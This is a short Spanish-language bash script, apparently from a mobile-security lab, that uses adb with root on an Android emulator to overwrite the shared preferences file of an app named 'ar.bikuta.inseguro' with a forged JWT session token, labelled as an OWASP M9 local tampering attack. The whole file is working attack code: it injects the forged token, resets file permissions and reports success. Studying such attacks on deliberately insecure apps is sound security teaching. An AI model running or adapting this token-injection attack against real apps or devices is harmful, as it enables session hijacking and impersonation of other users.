#!/bin/bash

# Verificar que se haya pasado un token como argumento
if [ -z "$1" ]; then
  echo "Error: Falta el token."
  echo "Uso: ./hack_token.sh <AQUI_PEGAS_TU_TOKEN_FALSIFICADO>"
  exit 1
fi

NUEVO_TOKEN=$1

# Armar el contenido del XML malicioso
XML_CONTENT="<?xml version='1.0' encoding='utf-8' standalone='yes' ?>
<map>
    <string name=\"jwt_token\">$NUEVO_TOKEN</string>
</map>"

echo "================================================="
echo "💻 Iniciando ataque de manipulación local (M9)..."
echo "================================================="

# 1. Obtenemos acceso root en el emulador
echo "[+] Obteniendo permisos root en el emulador..."
adb root
sleep 1

# 2. Inyectamos el archivo modificado directamente al sistema de archivos del celular
echo "[+] Sobrescribiendo sesion_insegura.xml con el token falsificado..."
adb shell "echo '$XML_CONTENT' > /data/data/ar.bikuta.inseguro/shared_prefs/sesion_insegura.xml"

# 3. Forzamos los permisos correctos por si acaso (a veces Android los bloquea)
adb shell "chmod 660 /data/data/ar.bikuta.inseguro/shared_prefs/sesion_insegura.xml"

echo "================================================="
echo "✅ ¡Ataque completado con éxito!"
echo "👉 Ahora ve a la aplicación y presiona el botón 'Refrescar perfil'."
echo "================================================="
